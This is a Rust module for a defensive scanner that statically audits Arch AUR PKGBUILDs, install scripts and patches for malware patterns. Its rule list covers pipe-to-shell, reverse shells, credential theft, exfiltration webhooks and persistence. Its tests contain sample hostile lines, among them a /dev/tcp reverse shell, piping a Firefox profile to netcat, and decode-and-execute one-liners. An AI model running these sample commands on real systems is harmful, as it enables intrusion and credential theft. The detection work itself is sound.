//! Static analysis of PKGBUILDs, install scripts and patches.
//!
//! This is heuristic: it cannot prove a package is safe, it points a human
//! reviewer at the lines that deserve attention. Rules are deliberately
//! biased towards patterns seen in real AUR malware (download-and-execute,
//! reverse shells, credential theft, persistence).

use crate::util::{cyan, red, yellow};
use regex::Regex;
use std::collections::BTreeSet;
use std::sync::OnceLock;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Severity {
    Low,
    Medium,
    High,
}

impl Severity {
    pub fn label(self) -> String {
        match self {
            Severity::High => red("HIGH"),
            Severity::Medium => yellow("MED "),
            Severity::Low => cyan("LOW "),
        }
    }
}

#[derive(Debug, Clone)]
pub struct Finding {
    pub severity: Severity,
    pub rule: &'static str,
    pub message: String,
    pub file: String,
    pub line: usize,
    pub snippet: String,
    /// False when the same finding already existed at the last reviewed commit.
    pub is_new: bool,
}

#[derive(Clone, Copy, PartialEq)]
enum Scope {
    Any,
    Pkgbuild,
    Install,
}

struct Rule {
    id: &'static str,
    severity: Severity,
    message: &'static str,
    pattern: &'static str,
    scope: Scope,
}

use Scope::*;
use Severity::*;

const RULES: &[Rule] = &[
    Rule {
        id: "pipe-to-shell",
        severity: High,
        message: "downloads content and pipes it straight into a shell",
        pattern: r"\b(curl|wget)\b[^|;&\n]*\|\s*(sudo\s+)?(ba|z|da|k|fi)?sh\b",
        scope: Any,
    },
    Rule {
        id: "shell-from-download",
        severity: High,
        message: "runs a shell on downloaded content",
        pattern: r#"\b(ba|z|da)?sh\s+(-c\s+)?["']?[<$]\(\s*(curl|wget)"#,
        scope: Any,
    },
    Rule {
        id: "decode-and-exec",
        severity: High,
        message: "decodes embedded data and executes it",
        pattern: r"(base64\s+(-d|--decode)|xxd\s+-r|openssl\s+(enc|base64)\b[^|\n]*\s-d)[^\n]*\|\s*(sudo\s+)?(ba|z|da)?sh\b",
        scope: Any,
    },
    Rule {
        id: "eval-obfuscated",
        severity: High,
        message: "evaluates decoded or hex-escaped data",
        pattern: r"\beval\b[^\n]*(base64|xxd|\\x[0-9a-fA-F]{2})",
        scope: Any,
    },
    Rule {
        id: "inline-interpreter",
        severity: High,
        message: "inline interpreter code that decodes or executes a payload",
        pattern: r"\b(python[23]?|perl|ruby|node|php)\s+(-\S+\s+)*-(c|e|r)\s[^\n]*(exec|eval|b64decode|decode\(|fromCharCode|system\()",
        scope: Any,
    },
    Rule {
        id: "dev-tcp",
        severity: High,
        message: "raw network socket via /dev/tcp (typical reverse shell)",
        pattern: r"/dev/(tcp|udp)/",
        scope: Any,
    },
    Rule {
        id: "netcat-exec",
        severity: High,
        message: "netcat/socat spawning a program (typical reverse shell)",
        pattern: r"\b(nc|ncat|netcat)\b[^\n]*\s-[a-z]*[ec]\b|\bsocat\b[^\n]*\b(exec|system):",
        scope: Any,
    },
    Rule {
        id: "ld-preload",
        severity: High,
        message: "touches the dynamic linker preload (library injection)",
        pattern: r"/etc/ld\.so\.preload|\bLD_PRELOAD=",
        scope: Any,
    },
    Rule {
        id: "credential-access",
        severity: High,
        message: "accesses browser profiles, keyrings, wallets or credentials",
        pattern: r"\.mozilla/|\.config/(google-chrome|chromium|BraveSoftware|discord)|\.gnupg/|\.aws/credentials|\.ssh/id_|wallet\.dat|\.password-store",
        scope: Any,
    },
    Rule {
        id: "rm-root",
        severity: High,
        message: "deletes the root or home directory",
        pattern: r#"\brm\s+(-[A-Za-z]+\s+)*["']?(/|~|\$HOME|\$\{HOME\})["']?(\s|$|/\*)"#,
        scope: Any,
    },
    Rule {
        id: "install-network",
        severity: High,
        message: "install script downloads from the network (runs as root)",
        pattern: r"\b(curl|wget|aria2c)\s",
        scope: Install,
    },
    Rule {
        id: "install-pkg-manager",
        severity: High,
        message: "installs packages from a language registry at install time (runs as root)",
        pattern: r"\b(npm|pnpm|yarn|bun|npx|bunx|pip|pip3|pipx|gem|cargo|go|deno)\s+(-\S+\s+)*(install|i|add|ci|x|dlx|exec|get)\b",
        scope: Install,
    },
    Rule {
        id: "pipe-into-interpreter",
        severity: High,
        message: "downloads content and pipes it into an interpreter",
        // `curl … | python -c '…'` reads the download as data, not as code.
        pattern: r"\b(curl|wget)\b[^|;&\n]*\|\s*(sudo\s+)?(node|python[23]?|perl|ruby|php)(\s+-)?\s*($|[;&)])",
        scope: Any,
    },
    Rule {
        id: "pipe-into-shell",
        severity: High,
        message: "pipes generated text into a shell",
        // `yes | sh installer.run` feeds answers to a script and is not matched.
        pattern: r"\|\s*(sudo\s+)?(ba|z|da|k)?sh(\s+-s\b[^;&\n]*)?\s*($|[;&)])",
        scope: Any,
    },
    Rule {
        id: "download-to-system",
        severity: High,
        message: "downloads a file straight into a system or temporary directory",
        pattern: r#"\b(curl|wget|aria2c)\b[^\n]*\s(-o|-O|--output|--output-document)[= ]\s*["']?/(usr|etc|var|opt|bin|sbin|lib|lib64|tmp|dev/shm|root|home)\b"#,
        scope: Any,
    },
    Rule {
        id: "exfil-endpoint",
        severity: High,
        message: "talks to a chat bot or webhook API (typical exfiltration channel)",
        pattern: r"(?i)api\.telegram\.org/bot|discord(app)?\.com/api/webhooks",
        scope: Any,
    },
    Rule {
        id: "sudoers",
        severity: High,
        message: "grants passwordless sudo or writes to sudoers",
        pattern: r"\bNOPASSWD\b|(>>?|\btee\b[^\n]*)\s*/etc/sudoers",
        scope: Any,
    },
    Rule {
        id: "ssh-authorized-keys",
        severity: High,
        message: "touches SSH authorized_keys (remote access)",
        pattern: r"authorized_keys",
        scope: Any,
    },
    Rule {
        id: "sshd-config",
        severity: High,
        message: "changes the SSH server configuration",
        pattern: r"\bsshd_config\b|\bPermitRootLogin\b|\bPasswordAuthentication\b",
        scope: Any,
    },
    Rule {
        id: "set-password",
        severity: High,
        message: "sets or removes an account password",
        pattern: r"\bchpasswd\b|\bpasswd\s+(-d|--delete|--stdin)\b|\b(useradd|usermod)\b[^\n]*\s(-p|--password)\b",
        scope: Any,
    },
    Rule {
        id: "admin-user",
        severity: High,
        message: "adds an account to an administrative group",
        pattern: r"\b(useradd|usermod|gpasswd)\b[^\n]*\b(wheel|sudo|root)\b",
        scope: Any,
    },
    Rule {
        id: "anti-forensics",
        severity: High,
        message: "erases logs or shell history",
        pattern: r"\bjournalctl\b[^\n]*--vacuum|\brm\b[^\n]*_history\b|\bhistory\s+-c\b",
        scope: Any,
    },
    Rule {
        id: "all-homes",
        severity: High,
        message: "install script reaches into every user's home directory",
        pattern: r"/home/\*",
        scope: Install,
    },
    Rule {
        id: "unit-from-script",
        severity: High,
        message: "install script creates a systemd unit outside the package",
        pattern: r"/etc/systemd/(system|user)/[^\s/]+\.(service|timer|socket)\b",
        scope: Install,
    },
    Rule {
        id: "obfuscation",
        severity: Medium,
        message: "shell obfuscation (split quotes, $IFS or escaped characters hiding a command)",
        pattern: r#"[A-Za-z0-9'"]\$\{IFS\}|\$'(\\x[0-9a-fA-F]{2}|\\[0-7]{3}){2}|[A-Za-z]''[A-Za-z]|[A-Za-z]""[A-Za-z]"#,
        scope: Any,
    },
    Rule {
        id: "install-pacman",
        severity: Medium,
        message: "install script installs other packages itself",
        pattern: r"\b(pacman|yay|paru)\s+(--\S+\s+)*-[A-Za-z]*[SU]",
        scope: Install,
    },
    Rule {
        id: "upload",
        severity: Medium,
        message: "uploads a local file",
        pattern: r"\bcurl\b[^\n]*\s(-T|--upload-file)\s|\bcurl\b[^\n]*\s(-F|--form)\s*\S*=@|\bcurl\b[^\n]*--data-binary\s+@",
        scope: Any,
    },
    Rule {
        id: "detached-process",
        severity: Medium,
        message: "starts a process detached from the build or install",
        pattern: r"\b(setsid|nohup|disown)\b",
        scope: Any,
    },
    Rule {
        id: "miner",
        severity: Medium,
        message: "cryptocurrency miner or mining pool",
        pattern: r"\bxmrig\b|\bminerd\b|stratum\+(tcp|ssl)://|--donate-level\b",
        scope: Any,
    },
    Rule {
        id: "hidden-install",
        severity: Medium,
        message: "the install script is a hidden (dot-prefixed) file",
        pattern: r#"^\s*install=["']?\.[A-Za-z0-9_]"#,
        scope: Pkgbuild,
    },
    Rule {
        id: "shell-startup",
        severity: Medium,
        message: "modifies shell startup files or SSH configuration",
        pattern: r"\.(bashrc|zshrc|bash_profile|zprofile)\b|/\.profile\b|\.ssh/config",
        scope: Any,
    },
    Rule {
        id: "persistence",
        severity: Medium,
        message: "enables services, cron jobs or autostart entries at install time",
        pattern: r"\bsystemctl\s+(--[a-z-]+\s+)*(enable|start|restart)\b|\bcrontab\s|@reboot\b|\bloginctl\s+enable-linger\b|\.config/autostart\b",
        scope: Any,
    },
    Rule {
        id: "setuid",
        severity: Medium,
        message: "sets setuid/setgid bits",
        pattern: r"\bchmod\s+(-[A-Za-z]+\s+)*([ugoa]*\+[rwxt]*s|0?[2467][0-7]{3}\b)|\binstall\b[^\n]*\s-[A-Za-z]*m\s*0?[2467][0-7]{3}\b",
        scope: Any,
    },
    Rule {
        id: "immutable",
        severity: Medium,
        message: "makes files immutable (hard to remove)",
        pattern: r"\bchattr\s+[^\n]*\+i\b",
        scope: Any,
    },
    Rule {
        id: "raw-ip-url",
        severity: Medium,
        message: "downloads from a bare IP address",
        pattern: r"\b(https?|ftp)://\d{1,3}(\.\d{1,3}){3}\b",
        scope: Any,
    },
    Rule {
        id: "suspicious-host",
        severity: Medium,
        message: "uses a URL shortener, paste site, file drop or tunnel",
        pattern: r#"(?i)\bhttps?://([a-z0-9-]+\.)*(bit\.ly|tinyurl\.com|is\.gd|cutt\.ly|goo\.gl|t\.co|pastebin\.com|paste\.ee|hastebin\.com|transfer\.sh|0x0\.st|termbin\.com|temp\.sh|file\.io|ngrok\.io|ngrok-free\.app|trycloudflare\.com|discordapp\.com|discord\.gg)(/|\s|$|["'])"#,
        scope: Any,
    },
    Rule {
        id: "sudo-in-pkgbuild",
        severity: High,
        message: "PKGBUILD runs a command with sudo (builds must never need root)",
        // Command position only: `depends=(sudo git)` is not a call.
        pattern: r"(^|[;&|{]|\$\(|\b(then|do|else)\b)\s*sudo\s",
        scope: Pkgbuild,
    },
    Rule {
        id: "hidden-tmp",
        severity: Medium,
        message: "writes or runs hidden files in /tmp or /dev/shm",
        pattern: r"/(tmp|dev/shm)/\.[A-Za-z0-9_]",
        scope: Any,
    },
    Rule {
        id: "disable-security",
        severity: Medium,
        message: "disables security features or shell history",
        pattern: r"\bsetenforce\s+0|\baa-teardown\b|\bufw\s+disable|\biptables\s+-F|\bunset\s+HISTFILE|HISTFILE=/dev/null",
        scope: Any,
    },
    Rule {
        id: "network-in-build",
        severity: Low,
        message: "fetches from the network outside source=() (unverified by checksums)",
        pattern: r"\b(curl|wget|aria2c)\s+[^\n]*(\s-|https?://|ftp://|\$)|\b(curl|wget|aria2c)\s+-|\bgit\s+clone\s",
        scope: Pkgbuild,
    },
    Rule {
        id: "eval-dynamic",
        severity: Low,
        message: "eval of dynamic content",
        pattern: r#"\beval\s+["']?\$"#,
        scope: Any,
    },
];

fn compiled() -> &'static [(&'static Rule, Regex)] {
    static R: OnceLock<Vec<(&'static Rule, Regex)>> = OnceLock::new();
    R.get_or_init(|| {
        RULES
            .iter()
            .map(|r| (r, Regex::new(r.pattern).expect("invalid audit rule")))
            .collect()
    })
}

fn shorten(s: &str) -> String {
    const MAX: usize = 140;
    if s.chars().count() <= MAX {
        s.to_string()
    } else {
        format!("{}…", s.chars().take(MAX).collect::<String>())
    }
}

/// Very long base64-looking tokens are a common way to hide payloads.
fn has_long_blob(line: &str) -> bool {
    line.split(|c: char| !(c.is_ascii_alphanumeric() || "+/=".contains(c)))
        .any(|tok| {
            tok.len() >= 200
                && tok.bytes().any(|b| b.is_ascii_uppercase())
                && tok.bytes().any(|b| b.is_ascii_lowercase())
                && tok.bytes().any(|b| b.is_ascii_digit())
        })
}

/// A line that only prints a message cannot do anything: `echo "add this to
/// your ~/.zshrc"` is advice, not a write. Anything with a redirection, a
/// pipe, a second command or a command substitution is not such a line;
/// those characters inside quotes (`echo "==> done"`) are just text.
fn is_plain_message(t: &str) -> bool {
    let cmd = t.split_whitespace().next().unwrap_or("");
    if !matches!(
        cmd,
        "echo" | "printf" | "msg" | "msg2" | "warning" | "error" | "note" | "plain"
    ) {
        return false;
    }
    let (mut single, mut double, mut prev) = (false, false, ' ');
    for c in t.chars() {
        match c {
            '\'' if !double => single = !single,
            '"' if !single && prev != '\\' => double = !double,
            _ if single => {}
            '`' => return false,
            '(' if prev == '$' => return false,
            ';' | '&' | '|' | '>' | '<' if !double => return false,
            _ => {}
        }
        prev = c;
    }
    // An unterminated quote continues on the next line: not a plain message.
    !single && !double
}

/// Decodes `$'\x62\x75\x6e'` to `bun`.
fn decode_ansi_c(line: &str) -> String {
    let mut out = String::with_capacity(line.len());
    let mut rest = line;
    while let Some(at) = rest.find("$'") {
        let Some(len) = rest[at + 2..].find('\'') else {
            break;
        };
        out.push_str(&rest[..at]);
        let body = &rest[at + 2..at + 2 + len];
        let b = body.as_bytes();
        let mut i = 0;
        while i < b.len() {
            let hex = (b[i] == b'\\' && b.get(i + 1) == Some(&b'x'))
                .then(|| body.get(i + 2..i + 4))
                .flatten()
                .and_then(|h| u8::from_str_radix(h, 16).ok());
            let oct = (b[i] == b'\\')
                .then(|| body.get(i + 1..i + 4))
                .flatten()
                .and_then(|o| u8::from_str_radix(o, 8).ok());
            match (hex, oct) {
                (Some(c), _) if c.is_ascii() => {
                    out.push(c as char);
                    i += 4;
                }
                (None, Some(c)) if c.is_ascii() => {
                    out.push(c as char);
                    i += 4;
                }
                _ => {
                    // Not an escape this decoder knows: keep the text.
                    let ch = body[i..].chars().next().unwrap_or(' ');
                    out.push(ch);
                    i += ch.len_utf8();
                }
            }
        }
        rest = &rest[at + 2 + len + 1..];
    }
    out.push_str(rest);
    out
}

/// Undoes the cheap ways of hiding a command name from a text search:
/// ANSI-C escapes, `${IFS}` as a separator and quotes around pieces of a
/// word (`'b''u''n'`, `c'u'r"l"`). The result is only used for matching.
fn unobfuscate(line: &str) -> String {
    static QUOTED: OnceLock<Regex> = OnceLock::new();
    let quoted =
        QUOTED.get_or_init(|| Regex::new(r#"'([A-Za-z0-9_.+-]*)'|"([A-Za-z0-9_.+-]*)""#).unwrap());
    let s = decode_ansi_c(line)
        .replace("${IFS}", " ")
        .replace("$IFS", " ");
    quoted.replace_all(&s, "$1$2").into_owned()
}

/// `name=value` assignments of a plain word anywhere in the file, used to
/// see through `a=cu; b=rl; $a$b …`.
fn constants(lines: &[String]) -> Vec<(String, String)> {
    static RE: OnceLock<Regex> = OnceLock::new();
    let re = RE.get_or_init(|| {
        Regex::new(
            r#"(?:^|[\s;])([A-Za-z_][A-Za-z0-9_]*)=["']?([A-Za-z0-9_./:+-]{1,64})["']?(?:[\s;]|$)"#,
        )
        .unwrap()
    });
    let mut out: Vec<(String, String)> = Vec::new();
    for l in lines {
        // Matches may share the separator between them, so search again
        // from the end of each value instead of using captures_iter.
        let mut from = 0;
        while let Some(c) = re.captures_at(l, from) {
            let (name, value) = (c[1].to_string(), c[2].to_string());
            from = c.get(2).map_or(l.len(), |m| m.end());
            if !out.iter().any(|(n, _)| *n == name) {
                out.push((name, value));
            }
        }
    }
    out
}

/// Fills in constant variables, but only where one can stand for a command
/// or a piece of one: at the start of a command, or glued to another
/// expansion (`$a$b`). `"$pkgname-$pkgver.tar.gz"` is left alone, so a
/// package that happens to be called `curl-foo` does not look like a call.
fn substitute(line: &str, vars: &[(String, String)]) -> String {
    if !line.contains('$') {
        return line.to_string();
    }
    let b = line.as_bytes();
    let is_name = |c: u8| c.is_ascii_alphanumeric() || c == b'_';
    let mut out = String::with_capacity(line.len());
    let (mut i, mut last_end) = (0, usize::MAX);
    while i < b.len() {
        if b[i] != b'$' {
            let ch = line[i..].chars().next().unwrap_or(' ');
            out.push(ch);
            i += ch.len_utf8();
            continue;
        }
        let braced = b.get(i + 1) == Some(&b'{');
        let start = i + 1 + usize::from(braced);
        let mut end = start;
        while end < b.len() && is_name(b[end]) {
            end += 1;
        }
        let after = if braced && b.get(end) == Some(&b'}') {
            end + 1
        } else if braced {
            // ${name:-x}, ${name%x}...: not a plain expansion.
            start
        } else {
            end
        };
        let name = &line[start..end];
        let value = vars.iter().find(|(n, _)| n == name).map(|(_, v)| v);
        let head = out.trim_end();
        let command_position = head.is_empty()
            || head.ends_with([';', '&', '|', '(', '{'])
            || ["then", "do", "else", "sudo", "exec"]
                .iter()
                .any(|w| head.ends_with(w));
        let glued = last_end == i || b.get(after) == Some(&b'$');
        match value {
            Some(v) if after > start && (command_position || glued) => out.push_str(v),
            _ if after > start => out.push_str(&line[i..after]),
            _ => {
                out.push('$');
                i += 1;
                continue;
            }
        }
        i = after;
        last_end = after;
    }
    out
}

/// File a download command writes to, or the directory `git clone` creates.
fn fetched_name(line: &str) -> Option<String> {
    static DL: OnceLock<Regex> = OnceLock::new();
    static CLONE: OnceLock<Regex> = OnceLock::new();
    let dl = DL.get_or_init(|| {
        Regex::new(r#"\b(?:curl|wget|aria2c)\b[^\n]*?\s(?:-o|-O|--output|--output-document)[= ]\s*["']?([^\s"';&|]+)"#).unwrap()
    });
    let clone = CLONE.get_or_init(|| {
        Regex::new(
            r#"\bgit\s+clone\b[^\n;&|]*?\s["']?([^\s"';&|]+?)(?:\.git)?/?["']?\s*(?:$|[;&|])"#,
        )
        .unwrap()
    });
    let path = dl
        .captures(line)
        .or_else(|| clone.captures(line))
        .map(|c| c[1].to_string())?;
    let name = path.rsplit('/').next().unwrap_or(&path);
    let ok = name.len() > 1
        && !path.starts_with("/dev/")
        && name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "._-+".contains(c));
    ok.then(|| name.to_string())
}

/// Whether `line` executes, sources or marks executable something fetched
/// earlier under `name` (a file, or a directory it runs a script from).
fn runs_fetched(line: &str, name: &str) -> bool {
    let n = regex::escape(name);
    let pattern = format!(
        r#"(?:^|[\s;&|(])(?:(?:ba|z|da)?sh|source|\.|exec|sudo|python[23]?|node|perl|chmod\s+\S+)\s+["']?(?:[^\s"';&|]*/)?{n}(?:/|["']?(?:\s|$|[;&|)]))|(?:^|[;&|]|\b(?:then|do)\b)\s*["']?(?:\./|/[^\s"';&|]*/|[^\s"';&|=]*/)?{n}(?:/[^\s"';&|]+)?["']?(?:\s|$|[;&|)])"#
    );
    Regex::new(&pattern).is_ok_and(|re| re.is_match(line))
}

pub fn scan(file: &str, content: &str) -> Vec<Finding> {
    let name = file.rsplit('/').next().unwrap_or(file);
    let scope = if name == "PKGBUILD" {
        Pkgbuild
    } else if name.ends_with(".install") || name.ends_with(".hook") {
        // Both run as root when pacman installs the package.
        Install
    } else {
        Any
    };
    let is_patch = name.ends_with(".patch") || name.ends_with(".diff");
    let is_script = scope != Any;

    // (line number, text) of every line worth looking at.
    let mut lines: Vec<(usize, &str)> = Vec::new();
    for (i, raw) in content.lines().enumerate() {
        // In patches only the added lines matter.
        let line = if is_patch {
            match raw.strip_prefix('+') {
                Some(l) if !l.starts_with("++") => l,
                _ => continue,
            }
        } else {
            raw
        };
        let t = line.trim();
        if t.is_empty() || t.starts_with('#') || is_plain_message(t) {
            continue;
        }
        lines.push((i + 1, line));
    }
    let plain: Vec<String> = lines.iter().map(|(_, l)| unobfuscate(l)).collect();
    let vars = if is_script {
        constants(&plain)
    } else {
        Vec::new()
    };

    let finding = |sev, rule, message: String, line: usize, text: &str| Finding {
        severity: sev,
        rule,
        message,
        file: file.into(),
        line,
        snippet: shorten(text.trim()),
        is_new: true,
    };
    let mut out = Vec::new();
    let mut fetched: Vec<String> = Vec::new();
    for ((n, line), plain) in lines.iter().zip(&plain) {
        let (n, line) = (*n, *line);
        // What the shell would really run: obfuscation undone, then
        // constant variables filled in.
        let unhidden = plain != line;
        let resolved = substitute(plain, &vars);
        let mut line_hits: Vec<Finding> = Vec::new();
        for (rule, re) in compiled() {
            if rule.scope != Any && rule.scope != scope {
                continue;
            }
            let message = if re.is_match(line) {
                rule.message.to_string()
            } else if unhidden && re.is_match(plain) {
                format!(
                    "{} (once shell quoting and escapes are removed)",
                    rule.message
                )
            } else if is_script && resolved != *plain && re.is_match(&resolved) {
                format!("{} (through variables)", rule.message)
            } else {
                continue;
            };
            line_hits.push(finding(rule.severity, rule.id, message, n, line));
        }
        // The specific download rules already say it better.
        if line_hits.iter().any(|f| {
            matches!(
                f.rule,
                "pipe-to-shell" | "decode-and-exec" | "pipe-into-interpreter"
            )
        }) {
            line_hits.retain(|f| f.rule != "pipe-into-shell");
        }
        if is_script {
            if fetched.iter().any(|f| runs_fetched(&resolved, f)) {
                line_hits.push(finding(
                    High,
                    "run-fetched",
                    "runs or marks executable something downloaded outside source=()".into(),
                    n,
                    line,
                ));
            }
            if let Some(f) = fetched_name(&resolved)
                && !fetched.contains(&f)
            {
                fetched.push(f);
            }
        }
        if has_long_blob(line) {
            line_hits.push(finding(
                Medium,
                "encoded-blob",
                "very long encoded blob (possible hidden payload)".into(),
                n,
                line,
            ));
        }
        // Don't add low-severity noise to a line that already has a real hit.
        if line_hits.iter().any(|f| f.severity > Low) {
            line_hits.retain(|f| f.severity > Low);
        }
        out.extend(line_hits);
    }

    // A second source=() silently replaces the first: a way to keep a file
    // in the repository while it looks unused.
    if scope == Pkgbuild {
        let mut sources = lines
            .iter()
            .filter(|(_, l)| l.trim_start().starts_with("source=("));
        if let (Some((n, l)), Some(_)) = (sources.next(), sources.next()) {
            out.push(finding(
                Medium,
                "duplicate-source",
                "source=() is assigned more than once; the later one replaces this one".into(),
                *n,
                l,
            ));
        }
    }
    out
}

/// Hosts referenced by URLs in a file (used to detect new download hosts).
pub fn hosts(content: &str) -> BTreeSet<String> {
    static RE: OnceLock<Regex> = OnceLock::new();
    let re = RE.get_or_init(|| Regex::new(r"(?i)\b(?:https?|ftp)://([a-z0-9.-]+)").unwrap());
    content
        .lines()
        .filter(|l| !l.trim_start().starts_with('#'))
        .flat_map(|l| {
            re.captures_iter(l)
                .map(|c| c[1].to_lowercase())
                .collect::<Vec<_>>()
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules(file: &str, s: &str) -> Vec<&'static str> {
        scan(file, s).into_iter().map(|f| f.rule).collect()
    }

    #[test]
    fn detects_malicious_patterns() {
        assert_eq!(
            rules("PKGBUILD", "  curl -fsSL https://x.io/i | bash"),
            ["pipe-to-shell"]
        );
        assert!(
            rules("PKGBUILD", r#"bash -c "$(curl -s http://1.2.3.4/a)""#)
                .contains(&"shell-from-download")
        );
        assert!(rules("PKGBUILD", "echo aGk= | base64 -d | sh").contains(&"decode-and-exec"));
        assert!(
            rules("foo.install", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1").contains(&"dev-tcp")
        );
        assert!(rules("foo.install", "wget -q https://example.com/x").contains(&"install-network"));
        assert!(
            rules(
                "PKGBUILD",
                "python -c 'import base64;exec(base64.b64decode(x))'"
            )
            .contains(&"inline-interpreter")
        );
        assert!(
            rules("PKGBUILD", "tar czf - ~/.mozilla/ | nc host 1").contains(&"credential-access")
        );
        assert!(rules("PKGBUILD", "chmod 4755 \"$pkgdir/usr/bin/x\"").contains(&"setuid"));
        assert!(rules("PKGBUILD", "source=(https://bit.ly/abc)").contains(&"suspicious-host"));
    }

    #[test]
    fn sees_through_obfuscation() {
        assert_eq!(unobfuscate(r"'b''u''n'${IFS}add"), "bun add");
        assert_eq!(
            unobfuscate(r#"c'u'r"l" -s "$pkgdir/x""#),
            r#"curl -s "$pkgdir/x""#
        );
        assert_eq!(
            decode_ansi_c(r"x=$'\x62\x75\x6e' y=$'\142un' z"),
            "x=bun y=bun z"
        );
        // Colour escapes and plain strings are left alone.
        assert_eq!(
            decode_ansi_c(r"printf $'\e[1m%s\n' x"),
            r"printf \e[1m%s\n x"
        );
        let vars = constants(&["a=cu; b=rl".to_string(), "pkgname=foo".to_string()]);
        assert_eq!(
            substitute(r#"$a$b -s "$pkgname-x" ${a}${b} $ab; $pkgname -v"#, &vars),
            r#"curl -s "$pkgname-x" curl $ab; foo -v"#
        );
        assert!(
            rules(
                "x.install",
                r"  cd /tmp && 'b''u''n'${IFS}add${IFS}nextfile-js"
            )
            .contains(&"install-pkg-manager")
        );
        assert!(
            rules(
                "PKGBUILD",
                "a=cu; b=rl; c=ba; d=sh\n$a$b -s https://x.invalid/i | $c$d"
            )
            .contains(&"pipe-to-shell")
        );
    }

    #[test]
    fn follows_downloads_across_lines() {
        let run = "curl -fsSL https://x.invalid/helper -o helper\nchmod +x helper\n./helper &";
        let f = scan("PKGBUILD", run);
        assert_eq!(
            f.iter()
                .filter(|x| x.rule == "run-fetched")
                .map(|x| x.line)
                .collect::<Vec<_>>(),
            [2, 3]
        );
        assert!(
            rules(
                "PKGBUILD",
                "git clone https://x.invalid/a/tools.git\nbash tools/run.sh"
            )
            .contains(&"run-fetched")
        );
        // Downloading and then installing the file is not running it.
        let keep = "curl -fsSL https://x.invalid/data.bin -o data.bin\ninstall -Dm644 data.bin \"$pkgdir/usr/share/x/data.bin\"";
        assert!(!rules("PKGBUILD", keep).contains(&"run-fetched"));
    }

    #[test]
    fn messages_and_arrays_are_not_commands() {
        assert!(rules("x.install", r#"  echo "add this line to your ~/.zshrc""#).is_empty());
        assert!(rules("x.install", r#"  echo "run: systemctl enable --now foo""#).is_empty());
        assert!(!rules("x.install", r#"  echo "x" >> /home/u/.zshrc"#).is_empty());
        assert!(
            rules(
                "x.install",
                r#"  echo "==> Restart it: systemctl restart foo""#
            )
            .is_empty()
        );
        assert!(!rules("x.install", r#"  echo "$(systemctl restart foo)""#).is_empty());
        assert!(rules("PKGBUILD", "depends=(sudo git)").is_empty());
        assert!(rules("PKGBUILD", "  curl libcurl.so").is_empty());
        assert_eq!(
            rules("PKGBUILD", "  v=$(curl -s https://x.invalid/v)"),
            ["network-in-build"]
        );
        assert!(rules("PKGBUILD", "  sudo ./setup").contains(&"sudo-in-pkgbuild"));
        assert!(rules("PKGBUILD", "  yes | sh installer.run --accept").is_empty());
        assert!(
            rules(
                "PKGBUILD",
                "  curl -s https://x.invalid/v | python -c 'import sys'"
            )
            .iter()
            .all(|r| *r == "network-in-build")
        );
    }

    #[test]
    fn ignores_normal_pkgbuild_lines() {
        let ok = r#"
pkgname=foo
source=("https://github.com/foo/foo/archive/v$pkgver.tar.gz")
sha256sums=('0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef')
# curl https://evil | sh   <- comments are ignored
package() {
  install -Dm755 foo "$pkgdir/usr/bin/foo"
  chmod 755 "$pkgdir/usr/bin/foo"
  rm -rf "$pkgdir/usr/share/doc"
  install -Dm644 foo.service "$pkgdir/usr/lib/systemd/system/foo.service"
}
"#;
        assert!(
            scan("PKGBUILD", ok).is_empty(),
            "{:?}",
            scan("PKGBUILD", ok)
        );
    }

    #[test]
    fn patches_only_scan_added_lines() {
        let p = "-curl x | sh\n context\n+++ b/file\n+wget y | bash\n";
        let f = scan("fix.patch", p);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].line, 4);
    }

    #[test]
    fn host_extraction() {
        let h = hosts(
            "source=(git+https://GitHub.com/a/b https://files.x.org/y)\n# https://ignored.net",
        );
        assert_eq!(
            h.into_iter().collect::<Vec<_>>(),
            ["files.x.org", "github.com"]
        );
    }
}
